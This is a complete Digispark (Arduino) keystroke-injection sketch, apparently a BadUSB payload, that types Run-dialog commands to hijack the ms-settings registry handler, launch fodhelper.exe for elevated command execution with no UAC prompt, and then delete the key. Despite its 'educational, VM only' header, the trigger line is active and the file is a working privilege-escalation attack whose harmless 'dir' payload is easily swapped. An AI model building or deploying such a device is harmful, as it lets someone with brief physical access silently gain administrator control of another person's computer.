#include "DigiKeyboard.h"

// ============================================================
// ⚠️ UAC BYPASS PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Opens an ELEVATED cmd on Desktop and runs dir — NO UAC prompt.
//    Uses fodhelper.exe bypass (ms-settings hijack in HKCU).
//    Requires English (US) keyboard layout.
//    NOTE: may be patched on newest Win11 builds.
//    To disable execution, comment out runDlg("fodhelper.exe");
// ============================================================

// Open Run dialog (Win+R), type command, press Enter
// Type string slowly — print() drops chars on long commands!
void typeStr(const char* s) {
  for (const char* p = s; *p; p++) {
    DigiKeyboard.write((uint8_t)*p);
    DigiKeyboard.delay(50);
  }
}

void runDlg(const char* cmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1500);
  typeStr(cmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // Step 1: hijack ms-settings handler -> payload runs elevated
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /d \"cmd /k cd /d %USERPROFILE%\\Desktop && dir\" /f");

    // Step 2: empty DelegateExecute (required for bypass)
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /d \"\" /f");

    // Step 3: fodhelper auto-elevates -> runs payload, NO UAC
    // ⛔ THIS LINE TRIGGERS THE PAYLOAD — comment to disable:
    // runDlg("fodhelper.exe");
    runDlg("fodhelper.exe");

    // Step 4: cleanup the hijacked key
    DigiKeyboard.delay(8000);
    runDlg("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
